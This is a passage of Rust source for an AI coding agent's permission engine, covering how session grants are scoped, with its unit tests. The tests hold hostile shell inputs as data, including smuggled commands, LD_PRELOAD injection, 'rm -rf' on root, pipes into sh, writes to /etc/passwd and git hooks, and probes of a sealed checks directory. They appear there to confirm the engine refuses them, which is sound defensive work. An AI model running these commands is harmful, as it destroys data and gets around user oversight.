    let target = match tool {
        "Bash" => crate::shell::strip_cd_cwd(input["command"].as_str().unwrap_or("").trim(), cwd).trim().to_string(),
        "Browser" => crate::tools::browser::unplaced(input).to_string(),
        _ => input.to_string(),
    };
    SessionGrant::Exact { tool: tool.to_string(), target }
}

/// The scope an answer has by the tool alone.
fn usual_grant(tool: &str, input: &Value, cwd: &Path, scratch: Option<&Path>) -> SessionGrant {
    let str_field = |key: &str| input.get(key).and_then(|v| v.as_str()).unwrap_or("").to_string();
    match tool {
        "Bash" => {
            let command = str_field("command");
            let stripped = crate::shell::strip_cd_cwd(command.trim(), cwd).trim().to_string();
            // The parts that need approval all share one prefix, possibly
            // chained with or piped into read-only ones (`pytest -q 2>&1 |
            // tail -20; pytest --version`): grant that prefix.
            if let Some(segments) = crate::shell::parse(&stripped).map(|s| crate::shell::bind_variables(&s)) {
                let places = segment_places(&stripped, cwd, segments.len());
                let in_scratch = |path: &Path| in_dir(path, scratch);
                let segments: Vec<_> = segments.iter().zip(&places).map(|(s, (_, targets))| without_writes_where(s, targets, &in_scratch)).collect();
                let needs: Vec<bool> = segments
                    .iter()
                    .zip(&places)
                    .map(|(s, (dirs, _))| !crate::shell::segment_read_only(s) && !makes_dirs_where(s, dirs, &in_scratch))
                    .collect();
                // A program fed by a pipe that needs approval (`pytest |
                // sort -o out`) is a filter used to write: not granted
                // alongside another program.
                let piped_writer = (1..segments.len()).any(|i| matches!(segments[i - 1].op.as_str(), "|" | "|&") && needs[i]);
                let prefixes: Option<Vec<String>> = segments
                    .iter()
                    .zip(&needs)
                    .filter(|(_, needs)| **needs)
                    .map(|(s, _)| s)
                    .map(|s| {
                        if s.writes_file() || !s.assignments.iter().all(|a| plain_assignment(a)) {
                            return None;
                        }
                        // The assignments the user saw are part of the grant.
                        let program = command_prefix(&s.words, cwd)?;
                        Some(s.assignments.iter().map(String::as_str).chain([program.as_str()]).collect::<Vec<_>>().join(" "))
                    })
                    .collect();
                if let Some(mut prefixes) = prefixes {
                    prefixes.sort_unstable();
                    prefixes.dedup();
                    match prefixes.len() {
                        1 => return SessionGrant::BashPrefix(prefixes.remove(0)),
                        // A few programs read as one answer; more is too
                        // broad to grant at a glance.
                        2..=3 if !piped_writer => return SessionGrant::BashPrefixes(prefixes),
                        _ => {}
                    }
                }
            }
            SessionGrant::Exact { tool: tool.to_string(), target: stripped }
        }
        "Write" | "Edit" | "MultiEdit" | "NotebookEdit" => {
            let raw = file_named(tool, input).unwrap_or("");
            let path = crate::config::normalize_path(&resolve_user_path(raw, cwd));
            // A protected file is granted on its own, never with the
            // workspace's other edits (U6).
            if !raw.is_empty() && path.starts_with(cwd) && crate::security::protected::reason(&path, cwd).is_none() {
                SessionGrant::WorkspaceEdits
            } else {
                SessionGrant::Exact {
                    tool: "Edit".to_string(),
                    target: path.display().to_string(),
                }
            }
        }
        "Read" | "Glob" | "Grep" => {
            let raw = input
                .get("file_path")
                .or_else(|| input.get("path"))
                .and_then(|v| v.as_str())
                .unwrap_or("");
            SessionGrant::Exact {
                tool: tool.to_string(),
                target: resolve_user_path(raw, cwd).display().to_string(),
            }
        }
        "WebFetch" => {
            let host = url_host(&str_field("url"));
            if host.is_empty() {
                SessionGrant::Tool(tool.to_string())
            } else {
                SessionGrant::Domain(host)
            }
        }
        // Sending is its own yes; what comes with it is asked for before.
        "Browser" | "Computer" if acts::may_last(tool, input) && !acts::of_call(tool, input).is_empty() && (acts::sending::alone(tool, input) || acts::sending::works(tool, input)) => {
            let mut to: Vec<(String, String)> = Vec::new();
            acts::sending::of_call(tool, input).iter().map(|s| (s.place.clone(), s.whom())).for_each(|one| if !to.contains(&one) { to.push(one) });
            SessionGrant::Sending { tool: tool.to_string(), to }
        }
        "Browser" => {
            let sites = crate::tools::browser::sites(input);
            if sites.is_empty() || sites.iter().any(String::is_empty) || !acts::may_last(tool, input) {
                SessionGrant::Exact { tool: tool.to_string(), target: crate::tools::browser::unplaced(input).to_string() }
            } else {
                SessionGrant::Sites(sites)
            }
        }
        "Computer" => match crate::tools::computer::programs(input) {
            // With the names of what it presses: another control is another act.
            programs if programs.is_empty() || !acts::may_last(tool, input) => SessionGrant::Exact { tool: tool.to_string(), target: input.to_string() },
            programs => SessionGrant::Programs(programs),
        },
        "Agent" => {
            let kind = input
                .get("subagent_type")
                .or_else(|| input.get("subagentType"))
                .and_then(|v| v.as_str())
                .unwrap_or("general-purpose");
            SessionGrant::Subagent(kind.to_string())
        }
        "Skill" => SessionGrant::Exact {
            tool: tool.to_string(),
            target: str_field("skill"),
        },
        // What it brings runs here: each one is asked about.
        "Plugins" => SessionGrant::Exact { tool: tool.to_string(), target: input.to_string() },
        _ => {
            let edits = crate::code::edit_targets(tool, input, cwd).is_some_and(|files| !files.is_empty());
            let inside = |path: &Path| in_dir(path, scratch) || path.starts_with(cwd) && crate::security::protected::reason(path, cwd).is_none();
            // Files are changed under the same answer whichever tool does
            // it, and one outside the project only as it was shown. What a
            // server's tool changes is known to the server alone.
            if !tool.starts_with("mcp__") && files_of(tool, input, cwd).iter().any(|(path, changed)| *changed && !inside(path)) {
                SessionGrant::Exact { tool: tool.to_string(), target: input.to_string() }
            } else if !edits {
                SessionGrant::Tool(tool.to_string())
            } else {
                SessionGrant::WorkspaceEdits
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn engine(mode: PermissionMode) -> PermissionEngine {
        PermissionEngine::new(
            PathBuf::from("/work/project"),
            vec![],
            mode,
            false,
            &PermissionsSettings::default(),
            &[],
            &[],
        )
    }

    /// Every pattern and text over a small alphabet, against the regular
    /// expression the pattern stands for.
    #[test]
    fn sandbox_mode_runs_what_it_holds_and_asks_for_the_rest() {
        let dir = tempfile::tempdir().unwrap();
        let cwd = meccha_sys::path::canonicalize(&dir.path()).unwrap();
        let e = PermissionEngine::new(cwd.clone(), vec![], PermissionMode::Default, true, &Default::default(), &[], &[]);
        let bash = |command: &str| e.check("Bash", &json!({"command": command}));
        assert!(matches!(bash("make all"), Decision::Ask(_)) && e.sandbox().is_none());
        if !e.sandbox_available() {
            return; // nothing to hold commands with: the mode is left out of the cycle
        }
        assert!(!e.offers_sandbox());
        e.set_users_mode(PermissionMode::Sandbox);
        let policy = e.sandbox().unwrap();
        assert!(policy.network != crate::tools::sandbox::Net::On && policy.hosts.is_empty() && policy.writable.contains(&cwd));
        assert_eq!(bash("make all"), Decision::Allow);
        assert_eq!(e.check("Write", &json!({"file_path": cwd.join("a.txt"), "content": ""})), Decision::Allow);
        assert!(matches!(e.check("Bash", &json!({"command": "make all", "sandbox": false})), Decision::Ask(_)));
        assert!(matches!(e.check("Write", &json!({"file_path": "/etc/hosts", "content": ""})), Decision::Ask(_)));
        assert!(matches!(bash("echo x > .git/hooks/pre-commit"), Decision::Ask(_)), "protected files still ask");
        assert!(!e.offers_sandbox(), "the tool list does not change with the mode");
        // Subagents are held by the same rules.
        assert!(e.child(PermissionMode::Sandbox).sandbox().is_some());
    }

    #[test]
    fn a_plan_gives_back_the_wider_mode_the_user_had_chosen_and_no_other() {
        let e = engine(PermissionMode::Default);
        e.set_users_mode(PermissionMode::BypassPermissions);
        e.enter_plan();
        assert_eq!(e.check("ExitPlanMode", &json!({"plan": "x"})), Decision::Ask("approve the plan and leave plan mode, then bypass permissions".into()));
        assert_eq!(e.leave_plan(), PermissionMode::BypassPermissions);
        assert!(e.users_bypass());
        // A mode the user did not choose is not given back.
        e.set_mode(PermissionMode::BypassPermissions);
        e.enter_plan();
        assert_eq!(e.leave_plan(), PermissionMode::AcceptEdits);
        // Nor one they left themselves.
        e.set_users_mode(PermissionMode::BypassPermissions);
        e.enter_plan();
        e.set_users_mode(PermissionMode::Plan);
        assert_eq!(e.leave_plan(), PermissionMode::AcceptEdits);
    }

    #[test]
    fn wildcards_match_what_their_regular_expression_matches() {
        fn words(alphabet: &[char], len: usize) -> Vec<String> {
            let mut all = vec![String::new()];
            let mut from = 0;
            for _ in 0..len {
                let to = all.len();
                for i in from..to {
                    for c in alphabet {
                        all.push(format!("{}{c}", all[i]));
                    }
                }
                from = to;
            }
            all
        }
        let texts = words(&['a', 'b', '\n', 'é'], 4);
        for pattern in words(&['a', 'b', '*', '?'], 4) {
            let source: String = pattern
                .chars()
                .map(|c| match c {
                    '*' => ".*".to_string(),
                    '?' => ".".to_string(),
                    c => regex::escape(&c.to_string()),
                })
                .collect();
            let re = regex::Regex::new(&format!("(?s)^{source}$")).unwrap();
            for text in &texts {
                assert_eq!(wildcard_match(&pattern, text), re.is_match(text), "{pattern:?} on {text:?}");
            }
        }
        // Characters special to a regular expression stand for themselves.
        assert!(wildcard_match("npm run (a|b).*", "npm run (a|b).test") && !wildcard_match("a.c", "abc"));
        // Many stars over a long text that almost matches stay quick to
        // refuse: the work is bounded by pattern length times text length.
        assert!(!wildcard_match(&format!("{}b", "*a".repeat(30)), &"a".repeat(20_000)));
    }

    #[test]
    fn sealed_checks_are_denied_to_file_tools_and_shell_in_every_mode() {
        let session = tempfile::tempdir().unwrap();
        let sealed = session.path().join("sealed-checks");
        let e = PermissionEngine::new(
            PathBuf::from("/work/project"),
            vec![],
            PermissionMode::BypassPermissions,
            false,
            &PermissionsSettings::default(),
            &[],
            &[],
        );
        e.seal_dir(&sealed);
        let inside = sealed.join("checks.json").display().to_string();
        let denied = |tool: &str, input: Value| matches!(e.check(tool, &input), Decision::Deny(reason) if reason.contains("sealed"));
        for (tool, input) in [
            ("Read", json!({"file_path": inside})),
            ("Write", json!({"file_path": inside, "content": "true"})),
            ("Edit", json!({"file_path": inside, "old_string": "a", "new_string": "b"})),
            ("Glob", json!({"pattern": "*", "path": sealed.display().to_string()})),
            ("Grep", json!({"pattern": "x", "path": sealed.display().to_string()})),
            ("Bash", json!({"command": format!("cat {inside}")})),
            ("Bash", json!({"command": format!("cd {} && ls", sealed.display())})),
        ] {
            assert!(denied(tool, input.clone()), "{tool} {input}");
        }
        // Not yet holding checks: an ancestor search and the bare name are fine.
        let parent = session.path().display().to_string();
        assert!(!denied("Grep", json!({"pattern": "x", "path": parent})));
        assert!(!denied("Bash", json!({"command": "grep -r sealed-checks src/"})));
        std::fs::create_dir_all(&sealed).unwrap();
        std::fs::write(sealed.join("checks.json"), "[]").unwrap();
        // Holding checks: a search from an ancestor, or any spelling of the name, is denied.
        assert!(denied("Grep", json!({"pattern": "x", "path": parent})));
        assert!(denied("Glob", json!({"pattern": "**/*", "path": "/"})));
        assert!(denied("Bash", json!({"command": "find ~ -path '*sealed-checks*'"})));
        assert!(denied("Read", json!({"file_path": format!("{parent}/./sealed-checks/../sealed-checks/checks.json")})));
        // Everything else is untouched, and subagents inherit the seal.
        assert!(matches!(e.check("Read", &json!({"file_path": "/work/project/src/main.rs"})), Decision::Allow));
        assert!(matches!(e.check("Bash", &json!({"command": "cargo test"})), Decision::Allow));
        let child = e.child(PermissionMode::BypassPermissions);
        assert!(matches!(child.check("Read", &json!({"file_path": inside})), Decision::Deny(_)));
    }

    #[test]
    fn session_grants_match_what_the_dialog_says() {
        let cwd = Path::new("/work/project");
        let grant = session_grant("Bash", &json!({"command": "cargo test --all"}), cwd);
        assert_eq!(grant, SessionGrant::BashPrefix("cargo test".into()));
        assert_eq!(grant.option_label(), "Yes, and don't ask again for `cargo test` commands");
        assert_eq!(grant.rule_text(), "Bash(cargo test:*)");
        assert_eq!(
            session_grant("Bash", &json!({"command": "ls -la && rm -rf x"}), cwd).option_label(),
            "Yes, and don't ask again for this exact command"
        );
        assert!(matches!(
            session_grant("Bash", &json!({"command": "rm -rf build"}), cwd),
            SessionGrant::Exact { .. }
        ));
        assert_eq!(
            session_grant("Edit", &json!({"file_path": "src/a.rs"}), cwd),
            SessionGrant::WorkspaceEdits
        );
        assert_eq!(
            session_grant("WebFetch", &json!({"url": "https://docs.rs/x"}), cwd).summary(),
            "won't ask again for requests to docs.rs, also ones that send data"
        );

        let e = engine(PermissionMode::Default);
        e.remember_session("Bash", &json!({"command": "cargo test --all"}));
        assert_eq!(e.check("Bash", &json!({"command": "cargo test -p foo"})), Decision::Allow);
        assert_eq!(e.check("Bash", &json!({"command": "cargo test"})), Decision::Allow);
        assert!(matches!(e.check("Bash", &json!({"command": "cargo testx"})), Decision::Ask(_)));
        assert!(matches!(
            e.check("Bash", &json!({"command": "cargo test; touch pwned"})),
            Decision::Ask(_)
        ));
        assert!(matches!(e.check("Bash", &json!({"command": "cargo test > out.txt"})), Decision::Ask(_)));
        assert!(matches!(e.check("Bash", &json!({"command": "RUSTFLAGS=x cargo test"})), Decision::Ask(_)));
        // A grant made with variables set covers that same environment only.
        assert_eq!(
            session_grant("Bash", &json!({"command": "PYTHONPATH=src python3 -m pytest -q 2>&1 | tail -3"}), cwd),
            SessionGrant::BashPrefix("PYTHONPATH=src python3 -m pytest".into())
        );
        e.remember_session("Bash", &json!({"command": "PYTHONPATH=src python3 -m pytest tests/a.py -q"}));
        assert_eq!(e.check("Bash", &json!({"command": "PYTHONPATH=src python3 -m pytest -x | tail -5"})), Decision::Allow);
        assert!(matches!(e.check("Bash", &json!({"command": "python3 -m pytest"})), Decision::Ask(_)));
        assert!(matches!(e.check("Bash", &json!({"command": "PYTHONPATH=lib python3 -m pytest"})), Decision::Ask(_)));
        assert!(matches!(
            e.check("Bash", &json!({"command": "PYTHONPATH=src LD_PRELOAD=x.so python3 -m pytest"})),
            Decision::Ask(_)
        ));
        assert!(matches!(
            session_grant("Bash", &json!({"command": "PYTHONPATH=$(pwd)/src python3 -m pytest"}), cwd),
            SessionGrant::Exact { .. }
        ));
        assert!(e.revoke_grant(&SessionGrant::BashPrefix("PYTHONPATH=src python3 -m pytest".into())));
        assert!(matches!(e.check("Bash", &json!({"command": "\"cargo test\" x"})), Decision::Ask(_)));
        e.remember_session("Edit", &json!({"file_path": "src/a.rs"}));
        assert_eq!(e.check("Write", &json!({"file_path": "src/b.rs"})), Decision::Allow);
        assert_eq!(e.session_grants().len(), 2);
        assert!(e.revoke_grant(&SessionGrant::BashPrefix("cargo test".into())));
        assert!(matches!(e.check("Bash", &json!({"command": "cargo test"})), Decision::Ask(_)));
    }

    fn scratch() -> PathBuf {
        let dir = "/tmp/meccha-u/s1";
        if cfg!(windows) { resolve_user_path(dir, Path::new("/")) } else { dir.into() }
    }

    #[test]
    fn writes_into_the_scratch_directory_never_ask() {
        let e = engine(PermissionMode::Default).with_scratch(Some(&scratch()));
        assert_eq!(e.check("Write", &json!({"file_path": "/tmp/meccha-u/s1/probe.py"})), Decision::Allow);
        assert!(matches!(e.check("Write", &json!({"file_path": "/tmp/meccha-u/s1/../elsewhere.py"})), Decision::Ask(_)));
        assert!(matches!(e.check("Write", &json!({"file_path": "src/main.rs"})), Decision::Ask(_)));
        let heredoc = "cat > /tmp/meccha-u/s1/probe.py <<'EOF'\nimport bpy\nEOF";
        assert_eq!(e.check("Bash", &json!({"command": heredoc})), Decision::Allow);
        assert!(matches!(e.check("Bash", &json!({"command": "cat > /tmp/other.py <<'EOF'\nx\nEOF"})), Decision::Ask(_)));
        // The program run after writing the script still needs approval,
        // and approving it grants the program, not this exact command.
        let run = format!("{heredoc}\nblender -b --python /tmp/meccha-u/s1/probe.py 2>&1 | tail -5");
        assert!(matches!(e.check("Bash", &json!({"command": run})), Decision::Ask(_)));
        e.remember_session("Bash", &json!({"command": run}));
        assert_eq!(e.session_grants(), vec![SessionGrant::BashPrefix("blender".into())]);
        let next = "mkdir -p /tmp/meccha-u/s1/t && cat > /tmp/meccha-u/s1/t/two.py <<'EOF'\nx\nEOF\nblender -b --python /tmp/meccha-u/s1/t/two.py";
        assert_eq!(e.check("Bash", &json!({"command": next})), Decision::Allow);
        assert!(matches!(e.check("Bash", &json!({"command": "mkdir -p /tmp/meccha-u/s1/t /etc/x"})), Decision::Ask(_)));
        // Subagents share the scratch directory; plan mode stays read-only.
        assert_eq!(e.child(PermissionMode::Default).check("Write", &json!({"file_path": "/tmp/meccha-u/s1/a"})), Decision::Allow);
        let plan = engine(PermissionMode::Plan).with_scratch(Some(&scratch()));
        assert!(matches!(plan.check("Write", &json!({"file_path": "/tmp/meccha-u/s1/a"})), Decision::Deny(_)));
    }

    #[test]
    fn a_variable_the_command_sets_is_judged_by_its_value() {
        let e = engine(PermissionMode::Default).with_scratch(Some(&scratch()));
        let render = "cd cathedral && S=/tmp/meccha-u/s1 && timeout 600 blender -b --python gen.py -- --out $S/look/a.png > ${S}/look/a.log 2>&1 | grep -E 'WROTE|Error' | head";
        assert!(matches!(e.check("Bash", &json!({"command": render})), Decision::Ask(_)));
        e.remember_session("Bash", &json!({"command": render}));
        assert_eq!(e.session_grants(), vec![SessionGrant::BashPrefix("blender".into())]);
        let next = "S=/tmp/meccha-u/s1; blender -b --python x.py > $S/b.log";
        assert_eq!(e.check("Bash", &json!({"command": next})), Decision::Allow);
        // Only literal values of names the environment does not carry.
        assert!(matches!(e.check("Bash", &json!({"command": "S=/etc; blender -b > $S/passwd"})), Decision::Ask(_)));
        assert!(matches!(e.check("Bash", &json!({"command": "PATH=/tmp/meccha-u/s1 && ls"})), Decision::Ask(_)));
        assert!(matches!(e.check("Bash", &json!({"command": "T=$HOME && blender > $T/x"})), Decision::Ask(_)));
        assert!(matches!(e.check("Bash", &json!({"command": "S=/tmp/meccha-u/s1; echo x > $SX/y"})), Decision::Ask(_)));
        assert!(catastrophic_reason("Bash", &json!({"command": "D=/ && rm -rf $D"})).is_some());
    }

    #[test]
    fn shell_writes_follow_where_the_command_cds_and_the_edit_grant() {
        let e = engine(PermissionMode::Default).with_scratch(Some(&scratch()));
        // `cd scratch && cat > probe.py` writes into scratch.
        let probe = "cd /tmp/meccha-u/s1 && cat > probe.py <<'EOF'\nimport bpy\nEOF";
        assert_eq!(e.check("Bash", &json!({"command": probe})), Decision::Allow);
        assert!(matches!(e.check("Bash", &json!({"command": "cd /etc && cat > probe.py <<'EOF'\nx\nEOF"})), Decision::Ask(_)));
        // Into the workspace, a shell write is an edit: asked until edits are allowed.
        let append = "cd cathedral && cat >> gen.py <<'EOF'\nx = 1\nEOF";
        assert!(matches!(e.check("Bash", &json!({"command": append})), Decision::Ask(_)));
        e.remember_session("Write", &json!({"file_path": "/work/project/notes.txt"}));
        assert_eq!(e.session_grants(), vec![SessionGrant::WorkspaceEdits]);
        assert_eq!(e.check("Bash", &json!({"command": append})), Decision::Allow);
        assert!(matches!(e.check("Bash", &json!({"command": "cat > /etc/x <<'EOF'\nx\nEOF"})), Decision::Ask(_)));
        assert!(matches!(e.check("Bash", &json!({"command": "cat > $HOME/x <<'EOF'\nx\nEOF"})), Decision::Ask(_)));
        // A file the user's rules guard stays guarded.
        let settings = PermissionsSettings { deny: vec!["Edit(.env)".into()], ..Default::default() };
        let guarded = PermissionEngine::new(PathBuf::from("/work/project"), vec![], PermissionMode::AcceptEdits, false, &settings, &[], &[]);
        assert!(!matches!(guarded.check("Bash", &json!({"command": "echo K=1 > .env"})), Decision::Allow));
        assert_eq!(guarded.check("Bash", &json!({"command": "echo done > status.txt"})), Decision::Allow);
    }

    #[test]
    fn a_chain_of_a_few_programs_grants_each_of_them() {
        let cwd = Path::new("/work/project");
        let chain = "python3 -m py_compile build.py && echo OK && timeout 2400 blender -b --python build.py 2>&1 | tail -5";
        let grant = session_grant("Bash", &json!({"command": chain}), cwd);
        assert_eq!(grant, SessionGrant::BashPrefixes(vec!["blender".into(), "python3 -m py_compile".into()]));
        assert_eq!(grant.option_label(), "Yes, and don't ask again for `blender` and `python3 -m py_compile` commands");
        let e = engine(PermissionMode::Default);
        e.remember_session("Bash", &json!({"command": chain}));
        assert_eq!(e.session_grants().len(), 2);
        assert_eq!(e.check("Bash", &json!({"command": chain})), Decision::Allow);
        assert_eq!(e.check("Bash", &json!({"command": "blender -b other.blend"})), Decision::Allow);
        assert!(matches!(e.check("Bash", &json!({"command": "blender -b x && make"})), Decision::Ask(_)));
        // Programs that are never granted by prefix keep it exact.
        assert!(matches!(session_grant("Bash", &json!({"command": "make && rm -rf build"}), cwd), SessionGrant::Exact { .. }));
    }

    #[test]
    fn a_lasting_answer_covers_what_was_shown_and_nothing_wider() {
        for (shown, covered, not_covered) in [
            ("kubectl -n staging get pods", "kubectl -n staging get pods", "kubectl -n prod delete deployment api"),
            ("git push origin main", "git push origin main", "git push --force origin main"),
            ("make -j4", "make -j8", "make deploy"),
            ("kubectl get pods", "kubectl get services", "kubectl delete pod x"),
            ("npm run build", "npm run build -- --watch", "npm run release"),
        ] {
            let e = engine(PermissionMode::Default);
            e.remember_session("Bash", &json!({"command": shown}));
            assert_eq!(e.check("Bash", &json!({"command": covered})), Decision::Allow, "{shown}: {covered}");
            assert!(matches!(e.check("Bash", &json!({"command": not_covered})), Decision::Ask(_)), "{shown}: {not_covered}");
        }
    }

    #[test]
    fn a_timing_or_priority_wrapper_does_not_hide_the_command() {
        let cwd = Path::new("/work/project");
        let grant = |c: &str| session_grant("Bash", &json!({"command": c}), cwd);
        assert_eq!(grant("time blender -b --python build.py 2>&1 | tail -8"), SessionGrant::BashPrefix("blender".into()));
        assert_eq!(grant("timeout -s KILL 600 make render"), SessionGrant::BashPrefix("make render".into()));
        assert!(matches!(grant("time"), SessionGrant::Exact { .. }));
        assert!(matches!(grant("nohup rm -rf build"), SessionGrant::Exact { .. }));

        let e = engine(PermissionMode::Default);
        e.remember_session("Bash", &json!({"command": "blender -b scene.blend"}));
        for wrapped in ["time blender -b x.blend", "nice -n 10 blender -b x", "timeout 3600 blender -b x", "nohup time blender -b x"] {
            assert_eq!(e.check("Bash", &json!({"command": wrapped})), Decision::Allow, "{wrapped}");
        }
        for other in ["time python3 x.py", "timeout 60 bash -c blender", "nice blender-tool"] {
            assert!(matches!(e.check("Bash", &json!({"command": other})), Decision::Ask(_)), "{other}");
        }
    }

    #[test]
    fn a_rule_on_another_tool_allows_no_command() {
        let decide = |rules: &[&str], command: &str| {
            let settings = PermissionsSettings { allow: rules.iter().map(|r| r.to_string()).collect(), ..Default::default() };
            let e = PermissionEngine::new(PathBuf::from("/work/project"), vec![], PermissionMode::Default, true, &settings, &[], &[]);
            matches!(e.check("Bash", &json!({"command": command})), Decision::Allow)
        };
        for rule in ["Read", "Read(*)", "Agent", "Glob", "Edit(**)", "WebFetch", "mcp__files__read", "mcp__*"] {
            for command in ["git init", "rm -rf build", "ls && touch made", "npm test | tee log"] {
                assert!(!decide(&[rule], command), "{rule} let `{command}` run");
            }
        }
        assert!(decide(&["Bash"], "git init"));
        assert!(decide(&["Read", "Bash(git *)"], "ls && git init"));
        assert!(!decide(&["Read", "Bash(git *)"], "git init && rm -rf build"));
    }

    #[test]
    fn prefixes_come_from_the_command_shape() {
        let cwd = Path::new("/work/project");
        let grant = |c: &str| session_grant("Bash", &json!({"command": c}), cwd);
        let prefix = |c: &str| match grant(c) {
            SessionGrant::BashPrefix(p) => p,
            other => panic!("{c}: {other:?}"),
        };
        assert_eq!(prefix("python3 -m pytest -q | tail -20"), "python3 -m pytest");
        assert_eq!(prefix("cd /work/project && python3 -m pytest -q 2>&1 | tail -40"), "python3 -m pytest");
        assert_eq!(prefix("python3.12 -m mypy src"), "python3.12 -m mypy");
        assert_eq!(prefix("cargo test 2>&1 | tail -5"), "cargo test");
        assert_eq!(prefix("cargo test 2>&1"), "cargo test");
        assert_eq!(prefix("FOO=1 make -j4"), "FOO=1 make");
        assert_eq!(prefix("npm test | grep -v warn | head -n 40"), "npm test");
        assert_eq!(prefix("npm run build -- --watch"), "npm run build");
        assert_eq!(prefix("uv run pytest -x"), "uv run pytest");
        assert_eq!(prefix("pytest | sed -n '1,20p'"), "pytest");
        assert_eq!(prefix("pytest -q tests/"), "pytest");
        assert_eq!(prefix("make lint"), "make lint");
        assert_eq!(prefix("helm lint charts/web"), "helm lint");
        assert_eq!(prefix("terraform plan"), "terraform plan");
        assert_eq!(prefix("git commit -m 'x'"), "git commit");
        assert_eq!(prefix("./gradlew build"), "./gradlew build");
        assert_eq!(prefix("mytool --flag value"), "mytool");
        assert_eq!(prefix("pwd && ls && make"), "make");
        assert_eq!(prefix("python -m pytest -q 2>&1 | tail; echo $?; python -m pytest --version | head -3"), "python -m pytest");
        for exact in [
            "pytest | sh",
            "pytest | sort -o out",
            "pytest | sed -n 'w x'",
            "pytest | uniq a b",
            "python3 script.py",
            "python3 -c 'import os'",
            "node index.js",
            "bash -c 'x'",
            "sudo make install",
            "rm -rf build",
            "git -C x commit",
            "FOO=$HOME make",
            "make > log.txt",
            "cat $(which x)",
            "xargs make",
            // Loops, conditionals and builtins name no program to grant.
            "for i in 1 2 3; do echo scanning $i; sleep 1; done",
            "echo building; echo 'error' >&2; exit 101",
            "if make; then echo ok; fi",
            "while true; do make; done",
        ] {
            assert!(matches!(grant(exact), SessionGrant::Exact { .. }), "{exact}");
        }
        // Exact grants drop the `cd <cwd> &&`, so the next identical call matches.
        assert_eq!(
            grant("cd /work/project && make && rm -rf build"),
            SessionGrant::Exact { tool: "Bash".into(), target: "make && rm -rf build".into() }
        );
        assert_eq!(grant("make && cargo build"), SessionGrant::BashPrefixes(vec!["cargo build".into(), "make".into()]));

        let e = engine(PermissionMode::Default);
        e.remember_session("Bash", &json!({"command": "cd /work/project && python3 -m pytest -q 2>&1 | tail -20"}));
        for allowed in [
            "python3 -m pytest tests/ | tail -n 5",
            "python3 -m pytest -x",
            "cd /work/project && python3 -m pytest -q 2>&1 | tail -40",
            "python3 --version && echo --- && python3 -m pytest -q 2>&1 | tail -20",
        ] {
            assert_eq!(e.check("Bash", &json!({"command": allowed})), Decision::Allow, "{allowed}");
        }
        for asks in [
            "python3 -m pytest | sh",
            "python3 -c 'x'",
            "python3 -m pytest; rm -rf x",
            "python3 -m pytest > report.txt",
            "python3 -m pytestx",
        ] {
            assert!(matches!(e.check("Bash", &json!({"command": asks})), Decision::Ask(_)), "{asks}");
        }
        assert!(matches!(e.check("Write", &json!({"file_path": "/etc/passwd"})), Decision::Ask(_)));
    }

    #[test]
    fn read_only_chains_are_allowed_in_every_engine() {
        let e = engine(PermissionMode::Default);
        let child = e.child(PermissionMode::Default);
        for cmd in [
            "cd /work/project && git status",
            "git log --oneline -20 2>&1 | head -30",
            "pwd && ls -la && git status 2>&1 | head -50",
            "git config user.name",
            "cd /work/project && git diff HEAD~1 --stat",
        ] {
            assert_eq!(e.check("Bash", &json!({"command": cmd})), Decision::Allow, "{cmd}");
            assert_eq!(child.check("Bash", &json!({"command": cmd})), Decision::Allow, "{cmd}");
        }
        for cmd in ["ls; rm -rf x", "cat $(rm x)", "echo hi > file", "find . -delete", "git status && git push"] {
            assert!(matches!(e.check("Bash", &json!({"command": cmd})), Decision::Ask(_)), "{cmd}");
        }
    }

    #[test]
    fn rules_apply_to_each_part_of_a_chain() {
        let mut settings = PermissionsSettings::default();
        settings.allow = vec!["Bash(npm test:*)".into()];
        settings.deny = vec!["Bash(rm *)".into()];
        settings.ask = vec!["Bash(git push:*)".into()];
        let e = PermissionEngine::new(PathBuf::from("/work/project"), vec![], PermissionMode::Default, false, &settings, &[], &[]);
        assert_eq!(e.check("Bash", &json!({"command": "npm test"})), Decision::Allow);
        assert_eq!(e.check("Bash", &json!({"command": "cd /work/project && npm test -- -u | tail"})), Decision::Allow);
        assert!(matches!(e.check("Bash", &json!({"command": "ls && rm -rf x"})), Decision::Deny(_)));
        assert!(matches!(e.check("Bash", &json!({"command": "git status; git push"})), Decision::Ask(_)));
        assert!(matches!(e.check("Bash", &json!({"command": "npm test && npm publish"})), Decision::Ask(_)));
        assert_eq!(e.configured_rules().len(), 3);
        assert!(e.remove_rule(RuleKind::Allow, "Bash(npm test:*)"));
        assert!(matches!(e.check("Bash", &json!({"command": "npm test"})), Decision::Ask(_)));
    }

    #[test]
    fn read_tools_are_auto_allowed_but_writes_ask() {
        let e = engine(PermissionMode::Default);
        assert_eq!(e.check("Read", &json!({"file_path": "src/main.rs"})), Decision::Allow);
        assert!(matches!(e.check("Write", &json!({"file_path": "src/main.rs"})), Decision::Ask(_)));
        assert!(matches!(e.check("Bash", &json!({"command": "cargo test"})), Decision::Ask(_)));
        assert_eq!(e.check("Bash", &json!({"command": "git status"})), Decision::Allow);
    }

    #[test]
    fn rules_allow_and_deny_specific_commands() {
        let mut settings = PermissionsSettings::default();
        settings.allow = vec!["Bash(cargo test *)".into(), "Read(src/**)".into()];
        settings.deny = vec!["Bash(rm *)".into()];
        let e = PermissionEngine::new(
            PathBuf::from("/work/project"),
            vec![],
            PermissionMode::Default,
            false,
            &settings,
            &[],
            &[],
        );
        assert_eq!(e.check("Bash", &json!({"command": "cargo test --all"})), Decision::Allow);
        assert!(matches!(e.check("Bash", &json!({"command": "cargo build"})), Decision::Ask(_)));
        assert!(matches!(e.check("Bash", &json!({"command": "rm -rf build"})), Decision::Deny(_)));
        assert_eq!(e.check("Read", &json!({"file_path": "src/lib.rs"})), Decision::Allow);
    }

    #[test]
    fn plan_mode_blocks_edits_and_mutating_shell() {
        let e = engine(PermissionMode::Plan);
        assert!(matches!(e.check("Write", &json!({"file_path": "a.txt"})), Decision::Deny(_)));
        assert!(matches!(e.check("Bash", &json!({"command": "touch x"})), Decision::Deny(_)));
        assert_eq!(e.check("Bash", &json!({"command": "ls -la"})), Decision::Allow);
        assert_eq!(
            e.check("Agent", &json!({"subagent_type": "Explore", "description": "x"})),
            Decision::Allow
        );
        assert!(matches!(
            e.check("Agent", &json!({"subagent_type": "general-purpose", "description": "x"})),
            Decision::Deny(_)
        ));
    }

    #[test]
    fn irreversible_and_external_actions_are_recognized_by_program() {
        let cwd = Path::new("/work/proj");
        let inside = |p: &Path| p.starts_with("/work/proj");
